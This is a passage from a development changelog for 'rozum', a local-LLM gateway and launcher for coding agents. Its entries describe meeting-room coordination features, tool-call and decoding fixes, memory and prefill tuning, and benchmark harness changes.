read from the request), the item is renamed to `exec_command` and the args become `{"cmd":"<patch
--fuzz heredoc>","login":true}` (reusing Method B's `apply_patch_block_to_fuzz`; raw-`apply_patch`
heredoc fallback). The gate leaves a genuine codex-with-apply_patch config — and Qwen's
apply_patch-via-shell (Method B) path — untouched. Validated: `unsupported call` eliminated, the
re-route fires + a `codex × gpt-oss fix` run passes because of it; unit test
`apply_patch_function_reroutes_to_exec_command`, gateway suite 50/50. The remaining `codex × gpt-oss`
reds are now proven model-level (malformed shell, temp-1.0 looping, `cargo new` subdir), documented in
`docs/matrix-failure-analysis.md` (RESOLUTION 2).

## meeting — presence emitted by the mcp-proxy (supersedes the Claude Code settings.json hooks)
Completed: 2026-06-18

The mcp-proxy now posts a `joined:` line on its first join and a `left:` line when the agent's
session ends, **over the agent's own session** — so the presence line carries the agent's handle
(unified with its messages, fixing the dual-handle wart), works for **every** agent (not just
Claude Code), and edits no user config. This replaces the earlier `rozum mcp install` Claude Code
`SessionStart`/`SessionEnd` hooks (which would double-post, were CC-only, and edited
`~/.claude/settings.json`): the hook-merge code + the `--no-hooks` flag are removed, so `rozum mcp
install` now just registers the MCP server. Posted once per proxy lifetime (not on reconnects);
`left:` is best-effort after the stdio session ends. (serde_json `preserve_order` is kept — harmless.)

## meeting — stable local identity (`rozum identity`); the human is one handle across launches
Completed: 2026-06-18

The local-default `Principal` (agent-meeting-coordination P1.6). The TUI + `rozum meetings post`
used to mint a fresh random session token each launch, so the operator showed up as a new
adjective-animal every time. Now `src/meeting/local_identity.rs` persists a stable `{token, display}`
in `~/.config/rozum/identity.json`; the human's clients (`MeetingClient::connect_as`, `meetings post`
without `--as`) present it, so the operator is **one participant across launches/clients**.
`rozum identity whoami` shows it; `rozum identity set-name <name>` sets the display (keeping the
token). Verified live (two posts → same `Sergiy · mellow-marten`) + a path-injected unit test.
First zero-config rung of the Principal model; auth / multiple-and-remote humans / cross-client
unification are later resolvers on the same seam.

## meeting — shared coordination room via `ROZUM_MEETING_ROOM`
Completed: 2026-06-18

Lets the operator route all agents into one shared room (e.g. `commons`) for a single overview,
instead of per-project rooms (agent-meeting-coordination P1.2). When `ROZUM_MEETING_ROOM=<name>` is
set, the mcp-proxy's auto-join uses `rooms.new` (create-or-open) for that named room instead of the
project room, and `rozum meetings post` honors the same room (precedence: `--room` >
`ROZUM_MEETING_ROOM` > the cwd project) so the presence-hook posts land where the agents are. New
`MeetingClient::enter_or_create` + `PostTarget::Shared` (create-or-open, unlike `Named` which opens
an existing room only). Verified live (post created + routed to `commons`; `meetings status` lists
it) + a unit test. Deferred (a daemon single-room→multi-room change, best shaped by dogfooding):
being in the project room AND `commons` at once; and a `rozum.toml [meeting]` config (env-only now).

## meeting — Claude Code presence hooks + coordination instructions
Completed: 2026-06-18

Continues the agent-meeting-coordination epic (P1.3 hooks + P1.4):

- `rozum mcp install` now also installs Claude Code **presence hooks** — `SessionStart`→ post
  `joined:` and `SessionEnd`→ post `left:` (calling `rozum meetings post --as claude`), so the room
  reflects agents arriving/leaving without depending on the model remembering. Merged into
  `~/.claude/settings.json` **non-destructively**: every existing key + hook (e.g. your `PreToolUse`)
  is preserved, it's idempotent, and `rozum mcp uninstall` reverts to a **byte-identical** file. Uses
  the correct session-lifecycle events (not per-turn `Stop`). `--no-hooks` skips them. Enabled
  serde_json `preserve_order` so editing a user's JSON config keeps their key order.
- Rewrote the mcp-proxy `instructions` (every connecting agent sees them) into a **coordination
  contract**: announce `working:` when starting, check the room before clashing on files/`responding`,
  ask when blocked, post `done:`/`blocked:` on finish, treat the human's messages as priority — on the
  agent's own judgement, not every step. Strengthened AGENTS.md "Meeting-room coordination".

380 lib + 15 bin tests green (4 mcp/hook unit tests). Verified live + reversibly on the real
settings.json. Next: global `commons` room + auto-join, TUI multi-room overview, the Principal layer.

## meeting — `rozum mcp install/uninstall` (bare agents auto-join meetings)
Completed: 2026-06-18

`rozum mcp install [--agent claude|codex|opencode|all]` registers the meeting `rozum mcp-proxy` in
an agent's MCP config, so a **bare `claude`/`codex` run** (no `rozum launch`) gets the `meeting.*`
tools + the channel and auto-joins its project's room. Uses each agent's **own `mcp add`/`mcp
remove`** so their config stays valid (no hand-edited JSON/TOML); idempotent (remove-then-add).
`rozum mcp uninstall` reverts. Verified live and reversibly: claude (user scope, ✔ Connected) and
codex both register then cleanly remove. opencode's `mcp add` is interactive → guidance-only for
now (a config-write is a follow-up). Pure `mcp_add_spec`/`mcp_remove_spec`/`expand_mcp_agents`
(3 unit tests). Part of the agent-meeting-coordination epic (P1.3); CC SessionStart/Stop presence
hooks are the next piece.

## meeting — `rozum meetings post` (one-shot post transport) + author display in the transcript
Completed: 2026-06-18

First increment of the **agent-meeting-coordination** epic (the meeting room as the collaboration
system — `docs/specs/agent-meeting-coordination.md`):

- `rozum meetings post <text> [--room <name>] [--as <display>]` — one-shot connect → join (the cwd
  project's room by default, or a named room) → submit → exit; **auto-spawns the daemon** if it
  isn't running. This is the transport the upcoming SessionStart/Stop coordination hooks call, and
  a handy human/script post. Core is `meeting::tui_client::post_once` (unit-tested: lands in the
  room; unknown room errors cleanly).
- **Author is now visible in the transcript:** `room.rs::submit` writes `base_name · handle`
  (e.g. `claude · spry-wren`) via the existing `identity::display_name`, instead of the bare
  minted handle — so readers see WHO posted (the agent name / `--as` value / `$USER`), which the
  coordination use case needs. De-dup stays by participant id, so this is cosmetic + safe.

Verified live (auto-spawn → post → on disk → author shows the name). 380 fast tests green. Fuller
Principal-based identity/display, the global room, auto-join, and the hooks are the next increments.

## x86 — scaffold the native x86 (Vulkan iGPU) engine slot, ready to fill without rework
Completed: 2026-06-18

Prepares the ground for the cross-vendor Vulkan iGPU engine (`docs/specs/x86-native-runtime.md`)
so the real engine drops into a named, compiling slot with no structural rework — no hardware
needed yet. New `src/x86/`:

- `X86NativeOptions`, `X86NativeBackend` (`impl ChatBackend` — errors with a self-documenting
  `NOT_IMPLEMENTED` message), `try_build_x86_backend` (logs + falls through until built), and
  `X86Engine` (`impl crate::engine::LocalEngine`) — a **second `LocalEngine` implementor** that
  proves the token-level seam fits a non-MLX engine (the native-engine-spi validation, sans GPU).
- The five compact components the spec decomposes the engine into are pre-shaped stub files with
  their contract + the test to write: `device`, `memory` (zero-copy `mmap` import), `tensor`,
  `kernels` (quant matmul / sdpa / rmsnorm / rope / swiglu …), `model` (per-family forward).
- Reachable + self-documenting: `engine = "x86-native"` (aliases `x86`/`vulkan`) is in
  `config.rs::ACCEPTED_ENGINES` with a `main.rs::build_choice` arm; NOT in the default auto-chain.
  `Cargo.toml` reserves the `x86-native` feature for the future Vulkan binding; the stub needs no
  deps, so the default CI keeps the contract honest (3 slot tests; 379 fast tests green).

To fill the slot: add the Vulkan dep under the feature, implement the component bodies (P0–P5), and
wire `chat` through the shared `engine::drive` (native-engine-spi A3, shaped against this consumer).

## cli — `rozum commit-msg` (small-first commit messages from the staged diff)
Completed: 2026-06-18

New subcommand `rozum commit-msg [--model <spec[,spec2]>] [--n-ctx N]`: reads `git diff --cached`,
builds the gate-shaped `commit_message_request`, runs it through a local model, and prints the
message. A single `--model` generates directly; a `small,big` comma-list builds the
`cascade::small_task_config(CommitMessage, …)` cascade — the small model answers and the
`CommitMessageGate` escalates to the big model only when the cheap answer is unusable. Model
defaults to `[runtime].model` from `rozum.toml`; errors cleanly when nothing is staged. This wires
the previously library-only small-model-cascade to a real CLI. `staged_diff_in` is split out and
unit-tested in a temp git repo; the model-call path is manual. Spec: `docs/specs/small-model-cascade.md`.

## bench — graceful gateway teardown (stop the agentic matrix from kernel-panicking the Mac)
Completed: 2026-06-18

The agentic matrix (`scripts/bench/agentic.sh`) could **reboot the host via a GPU kernel panic** —
not a RAM OOM. It tore each model's shared gateway down with `kill -INT` → 60s → an **unconditional
`kill -KILL`**; a SIGKILL landing while the MLX worker is inside a wedged Metal eval corrupts the
IOGPU driver's buffer accounting (`IOGPUGroupMemory::remove_memory_object() not found`) → panic →
reboot. Now the teardown is graceful: SIGINT → wait `TEARDOWN_GRACE` (180s, env-overridable) for a
clean exit → SIGKILL only as a loudly-flagged last resort → a `GPU_SETTLE` (8s) pause so the kernel
finishes async IOGPU reclamation before the next gateway allocates on the same Metal device. Also
adds `ROZUM_GATEWAY_UNLOAD_IDLE_SECS=0` to the gateway launch so the shared gateway isn't self-exited
(`clients_gone`) between the claude/codex phases. Harness-only; `bash -n` clean. Tracked in BUGS.md
BUG-001. The deeper rozum-side bounded-teardown (a Metal-eval timeout so Drop's join can't block
forever) is a deliberate tracked follow-up — it can't be validated without risking a reboot.

## meeting — channel-wakeup ported to the default daemon proxy
Completed: 2026-06-18

Channel-wakeup (push room activity into an idle Claude Code session as `<channel>` events) was
built in the **legacy** `proxy.rs`, but the P4 daemon refactor made `daemon_proxy.rs` the default
`rozum mcp-proxy` — stranding the whole feature (Tier-1 capability/pusher AND the Tier-3 piggyback
writer) on the now-unused legacy path. Ported the mechanism into `daemon_proxy.rs`:

- `initialize` captures the session peer and advertises `experimental:{"claude/channel":{}}`;
  instructions teach the agent to treat `<channel source="rozum" …>` events as a wakeup and fetch
  the authoritative delta via `meeting.wait_my_turn`.
- A per-session background task **disk-tails** the joined room (`store::read_since` from the
  proxy's `room_root` — no second daemon connection, no ghost participant; fits the daemon's
  "clients read disk directly" contract) and pushes `notifications/claude/channel` deltas
  fire-and-forget. It skips the agent's own entries (`participant_id`), primes past the backlog on
  join, and re-primes on a room switch; `read_since` is inclusive of `n`, so the cursor tracks
  next-n. Also carries the Tier-3 piggyback append (likewise previously legacy-only).
- `rooms.join` now also re-points the proxy's disk-read `room_root` (fixes a latent stale-room bug
  for `wait_my_turn` after a switch); `leave` idles the task.

4 new unit tests (render skip-own/format/seq, all-own→none, capability+instructions declared,
transcript_head primes-past-backlog + delivers-fresh). 387 fast tests green. Spec updated with the
daemon-proxy implementation note.

## cascade — task-typed small-first cascade (commit-message gate)
Completed: 2026-06-18

`src/cascade/tasks.rs` adds the **small-model-cascade**: bounded single-shot tasks run small-first
behind a cheap, task-specific validator gate that ACCEPTs a good cheap answer or ESCALATEs to the
big model. A thin preset over the existing cascade (one `AcceptanceCheck` + a two-tier config
builder + a prompt helper), not a new engine — health/backoff/budget/stats/lanes are inherited.

- `SmallTask::CommitMessage` + `small_task_config(task, small, big)` → a two-tier `CascadeConfig`
  (small=tier 0, big=tier 1, `AlwaysCheapest`; acceptance = `[StructuralCheck, <task gate>]`;
  self-signal + escalation affordance off — the task has a concrete validator, not a self-report).
- `CommitMessageGate` (free, deterministic): extracts the subject (first non-empty line, wrapping
  fence/quote/heading stripped) and ESCALATEs on empty / over-72-char / refusal / chatter-preamble /
  `<placeholder>`; otherwise ACCEPT. False-positive-safe (a legit "Fix commit message parser crash"
  accepts). `commit_message_request(diff)` builds the tight gate-shaped prompt.

10 fast tests (gate accept/escalate cases + e2e over a real `CascadeBackend` with mock backends:
good cheap answer accepts at tier 0 with the big tier never called, junk escalates once, and a
small-tier hit-rate batch where 3/4 cheap answers pass → big called exactly once). 383 fast tests
green. Spec: `docs/specs/small-model-cascade.md`. Deferred: process-gated task types (one-line-fix
via `cargo check`) and CLI wiring (`rozum commit-msg`).

## router — small-model RAG worker (rerank + grounded summarize); closes small-model-router
Completed: 2026-06-18

`src/router.rs` gains `RagWorker` — the P2 RAG counterpart to `ModelRouter`, same shape (tight
prompt, `temp 0`, `snap_to_label`, **never errors**) applied to retrieval post-processing:
- `rerank(query, hits)` judges each `rag_lite::Hit` `relevant`/`related`/`irrelevant`, **drops** the
  irrelevant ones, and reorders relevant-first with a **stable** sort — so a small model's coarse
  3-way verdict *refines* BM25 recall without scrambling the lexical order within a grade. A model
  failure / off-set reply keeps the hit as `related` (a conservative keep — never silently drop on a
  fumble).
- `summarize(query, hits)` condenses the survivors into an answer grounded **only** in their text;
  a blank/failed generation falls back to the top hit's snippet (capped on a char boundary).
- `rerank_and_summarize` / `grounded_answer(retriever, query, k)` compose the two with `rag_lite`
  recall into the end-to-end grounded step → `GroundedAnswer { hits, summary }`.

7 hardware-free unit tests over a scripted backend + an `#[ignore]` M4 eval `rag_worker_eval`
(Qwen3-4B drops a lexical decoy, ranks the answering doc first, grounds the summary). 373 fast tests
green. This closes the **small-model-router** track (classifier P1, cascade wiring P2, RAG worker P2).

## launch — rozum-launched codex now defaults to `medium` reasoning (was the user's global `xhigh`)
Completed: 2026-06-17

`rozum launch codex` now appends `-c model_reasoning_effort=medium` by default (skipped if the
operator passes their own). Codex inherits the user's global `model_reasoning_effort` — often
`xhigh`, which suits a frontier cloud model but on a LOCAL model burns minutes of reasoning for
little gain (measured codex on Qwen3-30B-A3B at 7+ min/task; fix 433 s, test hit the 600 s wall).
This is unconditional (not gated on `--lean`) and leaves the user's `~/.codex/config.toml` intact —
it's a launch-time override, like the provider flags. Supersedes the opt-in `--lean` codex cap;
`--lean` is once again a no-op for codex. The agentic benchmark's codex now runs at medium
automatically (it launches via `rozum launch`).

## launch + bench — `rozum launch opencode`; agentic benchmark adds opencode, defaults to 35B
Completed: 2026-06-17

`rozum launch opencode …` now works like claude/codex: it writes a temp opencode config defining an
OpenAI-compatible `rozum` provider pointed at the local gateway (`OPENCODE_CONFIG`) and defaults the
model to `-m rozum/local`. opencode's tools (edit/bash/read/…) are built in, so a provider-only config
suffices. Verified: `opencode run` fixes the reverse-cli bug on Qwen3.6-35B-A3B (PASS).

`scripts/bench/agentic.sh` now compares **three** agents — claude, codex, AND opencode (all via
`rozum launch`, reusing the resident shared gateway) — and both bench scripts default to just
`Qwen3.6-35B-A3B-4bit` (the standardized local model; override with `AGENTIC_MODELS=…` / args). Unit
test for the opencode config writer; bench scripts syntax-checked.

## launch — `--lean` now also caps codex reasoning effort to `medium`
Completed: 2026-06-17

`rozum launch codex --lean` now appends `-c model_reasoning_effort=medium`. Codex inherits the
user's global `model_reasoning_effort` (often `xhigh`), which on a LOCAL model burns long reasoning
chains for little gain — measured codex on Qwen3-30B-A3B taking 7+ min/task (fix 433 s, test hit the
600 s wall). A mock-codex study also showed the meta-tools/heavy-reasoning path traps weaker models
(see the codex patch-barrier investigation). Capping to `medium` roughly halves the wasted
generation. Opt-in (only with `--lean`); skipped if the operator passes their own
`model_reasoning_effort`. Extends the existing claude `--lean`; 5 unit tests.

## models — Qwen3.6-35B-A3B is now the top recommended local model
Completed: 2026-06-16

Reordered `RECOMMENDED` (`src/models.rs`) to lead with `Qwen3.6-35B-A3B-4bit`: the only model to
score a perfect 10/10 (claude 5/5 + codex 5/5) in the 2026-06-16 agentic matrix once this session's
gateway fixes landed (unique tool-call ids, constrained-decode default, name-first envelope,
tool-role, clients_gone). Dropped the stale OOM caveat from its notes — chunked prefill + the MLX
memory cap removed the prefill-OOM, and the full matrix ran it cleanly at ~25 GB peak on a 36 GB Mac.
30B-A3B is now framed as the lighter/more-headroom alternative. All `RECOMMENDED` consumers (the
launch picker, `rozum list`, builtin tools) iterate in order, so the new ordering surfaces everywhere.

## mlx — globally-unique tool-call ids (fixes claude `debug` read-loop on 35B)
Completed: 2026-06-16

The mlx backend minted each `tool_use` id as `call_{i}` where `i` is the index **within one
response** — so the counter RESET to `call_0` every turn and the same id recurred across the
conversation. The Anthropic/OpenAI contract requires `tool_use` ids unique within a conversation so
the client pairs each `tool_result` back to its call. Claude Code, receiving a `call_0` it had already
seen in a prior turn, could not pair the result and dropped the turn as `[Tool use interrupted]` /
`(no content)`. The model therefore **never saw the output of its own tool call** (e.g. the file it
just Read) and re-issued it forever — the 35B `debug` read-loop.

Captured the real CC requests (temporary `ROZUM_DUMP_REQ`) and proved it: across all 5 requests CC
sent for the 35B run, the `src/lib.rs` content was ABSENT — every Read turn was `[Tool use
interrupted]`. The gateway stream itself was textbook-clean (single `tool_use`, `stop_reason=tool_use`,
TTFT 1.5 s, no timeout), and the model edits correctly when the Read result is supplied — so the only
defect was the colliding id. Why it bit 35B and not 30B-A3B: 35B opens with TWO tool calls
(`call_0`+`call_1`), so its turn-2 `call_0` collides with an id already in the conversation; 30B-A3B
emits one call per turn and dodged it.

Fix: `next_tool_call_id()` — a process-monotonic counter, so every id is fresh across all turns and
requests. Verified: 35B claude went **4/5 → 5/5** (`debug` now PASSes, and fewer turns — no more
loop), 30B-A3B stays **5/5** (no regression). Unit test asserts uniqueness.

## constrain — tool-call envelope forces `name` before `arguments`
Completed: 2026-06-16

Direct-probe root-cause of why Qwen3.6-35B-A3B's tool calls vanish in a rich agentic context:
given a faithful Claude-Code-style history (ls → cargo test → line-numbered Read), the model opens
the tool call with `arguments` FIRST and never emits the required `name` — `{"arguments":{…}}`. Free
decode then closes it name-less (→ `parse_tool_calls` drops it, no `name`); constrained decode
correctly blocks the close (name required) but JSON permits whitespace, so the weak model degenerates
into `\r` spam instead of recovering to `,"name":…`. Either way the call is dropped and the agent
loops. NOT a model-capability limit: in a clean single-turn context the same model emits a correct
`{"name":"Edit",…}`.

Fix: the tool-call `envelope` schema is now an ORDERED object — `name` must precede `arguments`
(added `ordered` to `Schema::Object`, enforced in `match_object`; plain JSON-schema / structured-output
objects stay unordered). Probe-verified: the exact reproduction now yields a clean
`tool_use` Edit (was dropped text). 2 unit tests.

Honest scope: this fixes the malformed-tool-call class, but does NOT by itself fix the claude `debug`
e2e on 35B — in the FULL Claude Code context (large system prompt + tool set) the model read-loops and
never emits the Edit at all (a separate tool-SELECTION issue the minimal probes don't reproduce).

## gateway — Anthropic tool results now render under the `tool` role (was `user`)
Completed: 2026-06-16

Anthropic has no `tool` role: a tool result arrives inside a `user` message as a `tool_result`
block. `anthropic_messages_to_internal` mapped that message straight to `Role::User`, so the
backend rendered the result as a plain user turn — contradicting the code's own documented
contract (`mlx_native_backend.rs:455`: "rendered under the `tool` role") and diverging from the
OpenAI and Responses paths, which both emit `Role::Tool`. Under Qwen3.6's chat template
(`chat_template.jinja`), only the `tool` role gets the trained `<tool_response>…</tool_response>`
wrapper; under `user` the model sees a bare paste. Fixed: split each `tool_result` out of the
`user` message into its own `Role::Tool` message, preserving block order (two unit tests).

Honest scope: this was investigated as the cause of claude `debug` read-looping on Qwen3.6-35B-A3B
(the model re-reads a file instead of editing). It is NOT — an e2e re-run with the fix shows the
SAME read-loop and FAIL: the model simply never emits an `Edit` (0 Edit/Write across the run),
independent of tool-result formatting. That failure is a model/agentic-capability limit, not a
gateway bug. This change ships only as the correctness fix it is.

## mlx — constrained tool-call decoding ON by default (fixes Codex tool delivery)
Completed: 2026-06-16

`ROZUM_MLX_CONSTRAIN` was opt-in: the fast (unconstrained) decode relied on `serving`'s JSON-repair
to recover malformed tool calls. But a local model driven under a foreign (Codex/Claude) tool schema
emits a structurally-broken Qwen3.6 XML form — e.g. `<tool_call>{"function=exec_command">{…}}` — that
repair can't recover (it's neither valid JSON nor the `<function=…>` XML the parser knows), so
`parse_tool_calls` returns nothing, the agent silently drops the call, and loops.

Measured on Qwen3.6-35B-A3B (KEEP=1 transcripts): with constraints OFF, **Codex `fix` and `debug` both
fail** — the model knows the fix (`s.chars().rev().collect()`, `a + b`) but every apply path emits an
unparseable `<tool_call>` that Codex never executes, so the file is never edited. With constraints ON,
the masked sampler forces a valid `{"name":…,"arguments":…}` body the moment `<tool_call>` opens, and
**both pass** (final files correctly edited, zero malformed `function=` markers in the transcript).

Flipped `constrain_enabled()` to default ON; opt out with `ROZUM_MLX_CONSTRAIN=0`. Cost: the B=1 masked
path is ~2-3× slower per token and disables batching, but only for tool-bearing requests on dense/hybrid
models — exactly the agentic coding path where a dropped tool call wastes the whole turn. (Does NOT fix
the separate claude `debug` failure, which is a read-only stall in the loop-breaker, not a tool-call
format problem.)

## gateway — a manual shared gateway no longer self-exits on `clients_gone`
Completed: 2026-06-16

The agentic benchmark (`scripts/bench/agentic.sh`) loads each model once as a shared `rozum gateway`
and reuses it across tasks via `rozum launch` (no `--model`). In practice only the first 2-4 claude
tasks per model ran; the rest — and **every** codex task — returned `rc=2` (`no gateway running`),
instantly (0.0 s, 0 turns). Not the 35B prefill OOM `rc=2`: reproduced on tiny Qwen3-4B, where OOM is
impossible.

Root cause: the lifecycle watchdog spawns whenever `idle_exit || unload_on_idle || launch_managed`.
The mlx-native backend `can_reload()`, so `unload_on_idle` is true and the watchdog runs even for a
plain `rozum gateway`. Its lifecycle-exit branch `if seen_lease { "clients_gone" }` was **not** gated
behind `launch_managed`, so the moment the first `rozum launch` client's lease dropped in the gap
between two invocations (`in_flight==0 && live_leases==0`), the gateway `process::exit(0)`'d. The
`/usr/bin/time` rusage showed a ~22 s gateway lifetime instead of the full run. `ROZUM_GATEWAY_IDLE_SECS=0`
did not help — it only disables the `idle` exit reason, not `clients_gone`.

Fix: gate `seen_lease -> clients_gone` behind `launch_managed`, matching the documented contract — a
manual gateway exits only via `idle_secs`; a launch-managed daemon still frees everything when its last
client leaves. Verified end-to-end: the full agentic matrix (5 models × claude+codex × 5 tasks) now runs
with **0 `rc=2`** (was ~30), the shared gateway survives the whole per-model run, and codex — previously a
silent victim of the dead gateway — executes normally. This also re-measured the chunked-prefill relief:
Qwen3.6-35B-A3B served all 10 real agentic tasks at ~25.8 GB peak (under the cap), no OOM.

## mlx — chunked prefill for the dense paths + lower default chunk (35B memory headroom)
Completed: 2026-06-16

The final matrix's only infra failure was the 35B-A3B gateway OOMing during a big agent prompt's prefill.
Root cause: the **dense** `qwen3` / `qwen3_moe` Generate prefilled the whole prompt in **one forward**, so
the activation spike (attention scores `[T, ctx]` + MLP + `lm_head` over all T positions) was unbounded;
the **hybrid** Qwen3.6 path already chunked, but its 2048-token default still spiked.

Fork (`9fa852f4`): both dense Prefill states now process the prompt in chunks of `prefill_chunk_size()`,
advancing the KV cache across chunks and eval'ing **only the cache** between them — so MLX's lazy graph
skips `lm_head` on the discarded intermediate chunks (needed only for the final position) and the peak is
bounded to one chunk. Added `KeyValueCache::collect_eval` (default no-op; `ConcatKeyValueCache` pushes its
state arrays) so the generic dense Generate can force the per-chunk cache. **Byte-exact verified on
Qwen3-4B** (chunk=64 vs single-shot → identical greedy output). Also lowered `PREFILL_CHUNK_DEFAULT`
2048→1024 (the 2048 spike + ~25 GB resident + KV + cache topped the MLX cap on a 36 GB Mac → process-fatal
Metal OOM); prefix-reuse makes per-turn prefill incremental, so it only adds a few eval syncs on turn 1.
Env-tunable via `ROZUM_MLX_PREFILL_CHUNK`. `Cargo.toml` bumps the fork rev. (35B OOM relief reasoned, not
yet re-measured — needs RAM headroom; pair with `ROZUM_MLX_CACHE_GB=1`.)

## launch/mlx — coherent context window: auto = model max, `--n-ctx` honored, one number
Completed: 2026-06-16

The context window was reported inconsistently for mlx-native (the default backend): `resolve_n_ctx`
printed `context window: 32768 (auto)` (a fixed fallback — `auto_n_ctx` never read the config for the
non-mistralrs build), `register_n_ctx` advertised that 32768 in `/v1/models`, yet the backend actually
loaded the model's true max (`ready (context 40960)`) and the overflow guard used that. Three different
numbers, and `--n-ctx` was silently ignored by mlx (the constructor never received it).

Now there's one source of truth. `auto_n_ctx` reads the model's `max_position_embeddings` for mlx too
(via the now-ungated `cached_config_json` + new `model_max_ctx`); mlx grows its KV cache lazily per token
and RAM-preflights each request, so the full max is the safe default (no upfront cost — that's why no cap,
unlike the mistralrs path which still caps at `N_CTX_AUTO_CAP` because it pre-allocates the pool).
`MlxNativeBackend::new` now takes `max_ctx: Option<u32>`: `Some(n)` from a user `--n-ctx` caps the window
to `min(model_max, n)` (so `--n-ctx` finally works on mlx), `None` (tests) uses the full max. So
`resolve_n_ctx`'s printed value, `register_n_ctx`, `context_window()`, and the backend's "ready" line now
all agree. Unit test pins `auto_n_ctx("Qwen3-4B") == 40960`. `src/main.rs`, `src/mlx_native_backend.rs`.

## launch — `--lean` also stabilizes the system-prompt prefix for KV-cache reuse
Completed: 2026-06-16

`--lean` now adds `--exclude-dynamic-system-prompt-sections` in addition to stripping non-coding tools.
CC embeds per-machine bits — cwd, env, **git status**, memory paths — in the system prompt; git status
changes every time the agent edits a file, so the ~1.4K-token system+tools prefix changes every turn,
busting the prefix-KV cache and forcing a full re-prefill each turn. The flag relocates those sections
into the first user message, keeping the static prefix byte-identical → cached across turns. It's safe
(relocates, removes nothing — unlike stripping the system prompt, which is load-bearing and breaks the
agent). Each lever is independent: tool-strip is skipped if you manage tools yourself, exclude-dynamic
is skipped if you set `--system-prompt`. Verified: `fix` 4/5 (no regression; the miss is the usual
weak-model give-up), and successful runs dropped from ~10 turns to a consistent 6. `apply_lean_tools`
renamed to `apply_lean_flags`; 4 unit tests. `src/main.rs`.

## gateway — count tool schemas + tool results in the prompt-token estimate (accurate overflow guard)
Completed: 2026-06-16

`estimate_prompt_tokens` replaces the old `total_message_text` + `estimate_tokens` pair at all three
handlers (OpenAI / Responses / Anthropic). The old estimate counted only `Text` blocks, so it **ignored
the parts that dominate an agentic request**: prior tool-call args, **tool results** (file dumps /
command output — often the largest blocks), and the **tool schemas** (which the chat template renders
into the prompt — ~5K tokens for Claude Code's ~33 tools). It under-counted a real coding turn
several-fold, so the context-overflow preflight (`est > ctx_win`) could wave through a prompt that
actually blows the model's window. Discovered while measuring `--lean`: the estimate stayed flat (1732)
even as the tool count swung 27→35. The new estimate sums all block types + each tool's
name+description+schema. Unit test covers the tool-result and tool-schema contributions. `src/gateway.rs`.

**Investigated, NOT shipped — CC system-prompt stripping.** The other half of the prompt overhead is
Claude Code's system prompt (~1,400 tokens). Measured the CLI levers: `--bare` cuts it to ~27 tokens
(est −71%) and `--system-prompt <minimal>` replaces it (est −48%). But both **break the agent** on local
models — `--bare`: 0/3 on the simple `fix` task (the model runs but can't complete the tool loop) and
flaky on `build`; `--system-prompt` minimal: 0/3 on `build`. Unlike the tool schemas (pure overhead,
safely stripped by `--lean`), the system prompt is **load-bearing** — it carries the operating
instructions the weak local model depends on — so it is left intact. (`--exclude-dynamic-system-prompt-
sections` only *relocates* per-machine sections for cache reuse; it's not a size win.)

## launch — `rozum launch --lean`: strip non-coding tools from Claude Code (smaller local-model prompt)
Completed: 2026-06-16

Claude Code ships its full tool set on **every** request to the model. Measured on a real
`rozum launch claude` (Qwen3-4B): **33 tools = ~4,878 tool-schema tokens** of fixed overhead — and
most are non-coding (7 `mcp__rozum__*` meeting-room tools, `Cron*`, `Task*`, `Workflow`,
`Enter/ExitPlanMode`, `Enter/ExitWorktree`, `Skill`, `Agent`, `ScheduleWakeup`, `LSP`, `Web*`,
`NotebookEdit`). On a local quantized model with a 16–40K context that bloats the prompt + KV cache,
slows prefill, and gives a weak model more ways to derail.

`--lean` injects `--disallowedTools` with the non-coding list (+ `mcp__rozum` server-wildcard) →
**4 tools / ~761 tokens (−84%)**, leaving the Read/Write/Edit/Bash core. Important correction the
measurement forced: **`--allowedTools` is a permission whitelist, not a request shaper** — it left the
tool count unchanged (even +2); `--disallowedTools` is the flag that actually removes schemas from the
request. `apply_lean_tools` (`src/main.rs`) injects at the end of the program vector (the flag is
variadic), is a no-op for non-`claude` programs, and is skipped if the user already manages tools.
`--lean` is in `KNOWN_BOOL_FLAGS` so it hoists when placed after the program name. The agentic
benchmark (`scripts/bench/agentic.sh`) now passes `--lean` (it subsumes the old `--disallowedTools
AskUserQuestion`). CC's fixed system prompt isn't strippable via CLI, so `--lean` targets the tool
schemas (the bigger, variable half). 2 unit tests + verified e2e. `src/main.rs`, `scripts/bench/agentic.sh`.

## gateway — break agentic stuck-loops server-side (agents that can't stop when done)
Completed: 2026-06-16

**Why.** Weak local models driving `rozum launch claude/codex` often don't STOP after finishing a
task — they run to `--max-turns`. A real `rozum launch claude` transcript (Qwen3-4B, `fix` task) showed
the mechanism: the model applies the correct fix on its **first** `Edit`, then re-issues the
byte-identical edit; each retry fails with `String to replace not found` (the target text is gone), and
the model reads the error as "retry" rather than "already done". It also skips the verification step, so
it never gets the positive closure signal. Tool-call format is **not** at fault — it's a small-model
state-tracking limit (0.5–4B loop hard, Llama-1B `fix` = 442 turns; Qwen3-30B-A3B doesn't).

**What.** The gateway sees the whole conversation each turn, so it now detects the stuck signature and
short-circuits the next doomed turn with a synthetic stop. `detect_stuck_loop` + `chat_or_loopbreak`
(all three protocol handlers — OpenAI / Responses / Anthropic — route through it) + `synthetic_stop_stream`
(a one-shot `TextDelta` + `Done{EndTurn}` that every per-protocol serializer renders as an ordinary
`finish_reason: stop`). Two signatures, because the loop surfaces differently per harness:
1. **structured** — the same tool call (name+input) repeated ≥3× with **error** results (Codex /
   Responses, and CC when tool use completes);
2. **text-repeat** — CC headless *interrupts* its own doomed tool use and records the turn as a text
   placeholder (`[Tool use interrupted]` / `(no content)`), so the gateway never sees structured tool
   blocks. CC ping-pongs between a re-diagnosis and the interruption, so "N-in-a-row" misses it; instead
   we fire when any single assistant text recurs ≥3× within the recent 6-turn window.

**Verified e2e** (Qwen3-4B `fix`): the gateway logged `stuck_loop_broken`, the synthetic stop became
CC's final assistant turn, and the run concluded `subtype=success` at 7 turns instead of looping.
Thresholds are conservative (a healthy agent never re-sends a byte-identical failed call nor repeats the
same assistant text) — 5 unit tests cover both signatures and the distinct-progress non-firing case.
Also shipped as band-aids: `scripts/bench/agentic.sh` `MAX_TURNS` 30→15 and per-task
"you-are-DONE→STOP" prompt nudges (fix/debug also say "String to replace not found = already applied,
don't retry"). `src/gateway.rs`, `scripts/bench/agentic.sh`, `SPRINT.md`.

## mlx-native — cap MLX unified memory (no more 28 GB hoard / rc=2 cascade) + constrain back to opt-in
Completed: 2026-06-16

MLX kept freed Metal buffers cached and grew its footprint to a RAM fraction (~28 GB) regardless of
model size, which starved agent processes (the agentic-benchmark rc=2 cascade), pushed big models
near-OOM, and forced a per-task gateway reload. The vendored fork now exposes the mlx-c memory
